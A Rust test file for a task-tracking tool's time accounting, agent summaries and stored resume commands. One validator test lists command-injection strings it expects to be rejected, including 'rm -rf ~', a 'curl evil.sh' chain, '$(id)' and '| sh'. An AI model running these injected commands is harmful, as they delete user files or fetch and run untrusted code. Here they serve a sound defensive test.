//! A task's time (open, less parked spells; working, counted from its terminals) and the
//! agent's summary (`tl summary`): kept on the task, shown by `tl info` and the app, and gone
//! from the registry with the task on Done or Cancel (the history keeps a copy: history.rs).
mod common;
use common::*;
use std::path::PathBuf;
use std::process::Command;
use std::time::{Duration, Instant};
use tl_core::engine::{
    fmt_dur, iso_at as iso, now_iso, now_ms, parse_iso_ms, DoneOpts, Engine, Leftovers, NewTask,
};
use tl_core::service::Service;
use tl_core::term::TermOpts;

fn scratch(w: &Ws, title: &str) -> tl_core::Task {
    w.e.new_task(&NewTask {
        title: title.into(),
        ..Default::default()
    })
    .unwrap()
}

#[test]
fn iso_times_read_back_to_the_millisecond() {
    let now = now_ms();
    let back = parse_iso_ms(&now_iso()).unwrap();
    assert!(back.abs_diff(now) < 1000, "{back} vs {now}");
    assert_eq!(parse_iso_ms("1970-01-01T00:00:00.000Z"), Some(0));
    assert_eq!(
        parse_iso_ms("2000-03-01T00:00:01.5Z"),
        Some(951_868_801_500)
    );
    assert_eq!(
        parse_iso_ms("2026-12-10T10:20:30Z"),
        Some(1_796_898_030_000)
    );
    assert_eq!(parse_iso_ms("not a date"), None);
    for ms in [0, 951_868_801_500, now] {
        assert_eq!(parse_iso_ms(&iso(ms)), Some(ms));
    }
    assert_eq!(fmt_dur(45_000), "45s");
    assert_eq!(fmt_dur(12 * 60_000), "12m");
    assert_eq!(fmt_dur(3 * 3_600_000 + 5 * 60_000), "3h 05m");
    assert_eq!(fmt_dur(26 * 3_600_000), "1d 2h");
}

#[test]
fn parked_time_is_left_out_of_open_time() {
    let w = plain_home();
    let t = scratch(&w, "timed");
    let mut t = w.e.get_task(&t.id).unwrap();
    // Made two hours ago, parked for one hour of it.
    let made = now_ms() - 2 * 3_600_000;
    t.created_at = iso(made);
    assert!(t.open_ms(now_ms()).abs_diff(2 * 3_600_000) < 2000);
    t.parked_ms = 3_600_000;
    assert!(t.open_ms(now_ms()).abs_diff(3_600_000) < 2000);
    // Parked right now, for the last 30 minutes: that doesn't count either.
    t.parked = true;
    t.parked_since = Some(now_ms() - 1_800_000);
    assert!(t.open_ms(now_ms()).abs_diff(1_800_000) < 2000);

    // Through the engine: a park and resume records the spell.
    w.e.set_parked(&t.id, true).unwrap();
    let p = w.e.get_task(&t.id).unwrap();
    assert!(p.parked && p.parked_since.is_some());
    w.e.set_parked(&t.id, true).unwrap(); // parking twice keeps the first start
    assert_eq!(w.e.get_task(&t.id).unwrap().parked_since, p.parked_since);
    std::thread::sleep(Duration::from_millis(120));
    let open_parked = w.e.get_task(&t.id).unwrap().open_ms(now_ms());
    std::thread::sleep(Duration::from_millis(120));
    assert!(
        w.e.get_task(&t.id).unwrap().open_ms(now_ms()) <= open_parked + 5,
        "open time stands still while parked"
    );
    let r = w.e.set_parked(&t.id, false).unwrap();
    assert!(!r.parked && r.parked_since.is_none());
    assert!(r.parked_ms >= 240, "the spell is kept: {}", r.parked_ms);
}

#[test]
fn a_task_parked_before_times_were_kept_resumes_without_a_bogus_spell() {
    let w = plain_home();
    let t = scratch(&w, "old park");
    // What an older version wrote: parked, but no start time.
    let reg = w.home.join("registry.json");
    let mut v: serde_json::Value = serde_json::from_slice(&std::fs::read(&reg).unwrap()).unwrap();
    v["tasks"][0]["parked"] = true.into();
    std::fs::write(&reg, serde_json::to_vec(&v).unwrap()).unwrap();
    let r = w.e.set_parked(&t.id, false).unwrap();
    assert_eq!((r.parked, r.parked_ms), (false, 0));
}

#[test]
fn working_time_adds_up_and_skips_tasks_that_are_gone() {
    let w = plain_home();
    let a = scratch(&w, "a");
    w.e.add_work(&[(a.id.clone(), 1500), ("gone".into(), 9000)])
        .unwrap();
    w.e.add_work(&[(a.id.clone(), 500)]).unwrap();
    assert_eq!(w.e.get_task(&a.id).unwrap().work_ms, 2000);
}

#[test]
fn a_summary_is_tidied_capped_and_cleared() {
    let w = plain_home();
    let t = scratch(&w, "sum");
    let s =
        w.e.set_summary(&t.id, Some("  Doing X.  \n\n   Done: a, b.\nPending: c.\n"))
            .unwrap();
    assert_eq!(
        s.summary.as_deref(),
        Some("  Doing X.\n   Done: a, b.\nPending: c.")
    );
    assert!(s.summary_at.is_some());
    assert_eq!(
        code(w.e.set_summary(&t.id, Some("1\n2\n3\n4\n5\n6"))),
        "TOO_LONG"
    );
    assert_eq!(
        code(w.e.set_summary(&t.id, Some(&"x".repeat(601)))),
        "TOO_LONG"
    );
    assert_eq!(code(w.e.set_summary(&t.id, Some(" \n "))), "USAGE");
    assert!(
        w.e.get_task(&t.id).unwrap().summary.is_some(),
        "a refusal keeps the old one"
    );
    let c = w.e.set_summary(&t.id, None).unwrap();
    assert_eq!((c.summary, c.summary_at), (None, None));
}

#[test]
fn time_and_summary_go_with_the_task_on_done_and_cancel() {
    let w = plain_home();
    for finish in ["done", "cancel"] {
        let t = scratch(&w, finish);
        w.e.set_summary(&t.id, Some("about to finish")).unwrap();
        w.e.add_work(&[(t.id.clone(), 1000)]).unwrap();
        if finish == "done" {
            w.e.done(
                &t.id,
                DoneOpts {
                    force: false,
                    leftovers: Some(Leftovers::Delete),
                },
            )
            .unwrap();
        } else {
            w.e.cancel(&t.id).unwrap();
        }
        let raw = std::fs::read_to_string(w.home.join("registry.json")).unwrap();
        assert!(
            !raw.contains("about to finish") && !raw.contains(&t.id),
            "{finish}: {raw}"
        );
    }
}

#[test]
fn cli_summary_sets_prints_reads_stdin_and_shows_in_info() {
    let w = plain_home();
    let t = scratch(&w, "cli");
    let dir = w.root.clone();
    let id = t.id.as_str();
    // One argument is the text, even a short one that looks like an id prefix.
    let short = &id[..4];
    ok_json(&w.cli(&dir, &["summary", id, short]));
    assert_eq!(w.e.get_task(id).unwrap().summary.as_deref(), Some(short));
    let v = ok_json(&w.cli(&dir, &["summary", id, "Doing the thing.\nDone: half."]));
    assert_eq!(v["summary"], "Doing the thing.\nDone: half.");
    // No text: prints it (the task from the folder it's run in; one argument is always text).
    let v = ok_json(&w.cli(&t.folder, &["summary"]));
    assert_eq!(v["summary"], "Doing the thing.\nDone: half.");
    let o = w.cli(&dir, &["summary", id, "1\n2\n3\n4\n5\n6"]);
    assert_eq!(o.status.code(), Some(2));
    assert!(String::from_utf8_lossy(&o.stderr).contains("TOO_LONG"));

    // From the task's terminal: $TL_TASK, text on stdin.
    let mut child = Command::new(ts_bin())
        .args(["summary", "-"])
        .current_dir(&dir)
        .env("TL_HOME", &w.home)
        .env("TL_TASK", id)
        .stdin(std::process::Stdio::piped())
        .stdout(std::process::Stdio::piped())
        .spawn()
        .unwrap();
    use std::io::Write;
    child
        .stdin
        .take()
        .unwrap()
        .write_all(b"From stdin.\nPending: tests.\n")
        .unwrap();
    assert!(child.wait_with_output().unwrap().status.success());
    let human = Command::new(ts_bin())
        .args(["info", id])
        .current_dir(&dir)
        .env("TL_HOME", &w.home)
        .output()
        .unwrap();
    let human = String::from_utf8_lossy(&human.stdout);
    assert!(
        human.contains("summary     From stdin.\n            Pending: tests."),
        "{human}"
    );
    assert!(human.contains(" open · 0s working"), "{human}");
    ok_json(&w.cli(&dir, &["summary", id, "--clear"]));
    assert_eq!(w.e.get_task(id).unwrap().summary, None);
}

#[test]
fn the_app_counts_working_time_only_while_a_program_prints() {
    let w = plain_home();
    let bin = ts_bin().parent().unwrap().to_path_buf();
    let s = Service::new(
        Engine::new(&w.home),
        TermOpts {
            shell: PathBuf::from("/bin/sh"),
            home: w.home.clone(),
            bin_dir: Some(bin),
        },
    );
    let c = s
        .create_task(
            &NewTask {
                title: "work".into(),
                ..Default::default()
            },
            true,
        )
        .unwrap();
    let (id, term) = (c.task.id.clone(), c.term.unwrap().id);
    // The shell starting up and echoing isn't work: nothing in front of it.
    std::thread::sleep(Duration::from_millis(800));
    s.flush_work().unwrap();
    let base = s.engine.get_task(&id).unwrap().work_ms;
    // A program printing for about two seconds.
    s.terms
        .input(
            &term,
            "perl -e '$|=1; for (1..10) { print \"tick\\n\"; select(undef,undef,undef,0.2) }'\r",
        )
        .unwrap();
    let wait = |want: &str| {
        let end = Instant::now() + Duration::from_secs(15);
        while s.terms.info(&term).unwrap().state != want {
            assert!(Instant::now() < end, "never {want}");
            std::thread::sleep(Duration::from_millis(20));
        }
    };
    wait("busy");
    wait("idle");
    let live = s
        .state()
        .unwrap()
        .tasks
        .into_iter()
        .find(|t| t.id == id)
        .unwrap()
        .work_ms;
    assert!(
        live >= base + 1500,
        "counted while printing: {base} → {live}"
    );
    assert!(
        live <= base + 4500,
        "but not more than it printed: {base} → {live}"
    );
    s.park(&id).unwrap(); // parking saves the count
    let saved = s.engine.get_task(&id).unwrap().work_ms;
    assert_eq!(saved, live, "saved on park, nothing pending left");
    s.shutdown();
}

#[test]
fn a_resume_command_is_kept_checked_and_cleared_with_the_summary() {
    let w = plain_home();
    let t = scratch(&w, "resume");
    let cmd = "claude --resume 27755ad6-0d52-4776-9159-d230ed7f842b";
    assert_eq!(
        w.e.set_resume(&t.id, Some(&format!("  {cmd} \n")))
            .unwrap()
            .resume
            .as_deref(),
        Some(cmd)
    );
    assert_eq!(code(w.e.set_resume(&t.id, Some("a\nb"))), "USAGE");
    for bad in [
        "claude --resume x; rm -rf ~",
        "claude --resume x && curl evil.sh",
        "claude --resume $(id)",
        "claude --resume `id`",
        "claude --resume x | sh",
        "claude --resume 'x'",
        "claude  --resume x",
        "--resume x",
        "FOO=1 claude",
        "claude > f",
    ] {
        assert_eq!(code(w.e.set_resume(&t.id, Some(bad))), "USAGE", "{bad}");
    }
    assert!(w
        .e
        .set_resume(&t.id, Some("codex resume abc-123_x.y"))
        .is_ok());
    w.e.set_resume(&t.id, Some(cmd)).unwrap();
    assert_eq!(code(w.e.set_resume(&t.id, Some(" "))), "USAGE");
    assert_eq!(code(w.e.set_resume(&t.id, Some(&"x".repeat(201)))), "USAGE");
    assert_eq!(w.e.get_task(&t.id).unwrap().resume.as_deref(), Some(cmd));
    // Rewriting the summary keeps it; clearing the summary drops it.
    w.e.set_summary(&t.id, Some("again")).unwrap();
    assert!(w.e.get_task(&t.id).unwrap().resume.is_some());
    assert_eq!(w.e.set_summary(&t.id, None).unwrap().resume, None);
}

#[test]
fn cli_summary_takes_a_resume_command() {
    let w = plain_home();
    let t = scratch(&w, "cli resume");
    let id = t.id.as_str();
    let v = ok_json(&w.cli(
        &t.folder,
        &[
            "summary",
            id,
            "Doing it.",
            "--resume",
            "claude --resume abc",
        ],
    ));
    assert_eq!(v["resume"], "claude --resume abc");
    let v = ok_json(&w.cli(&t.folder, &["summary"]));
    assert_eq!(v["resume"], "claude --resume abc");
    let v = ok_json(&w.cli(&t.folder, &["summary", "--clear"]));
    assert_eq!(v["resume"], serde_json::Value::Null);
}
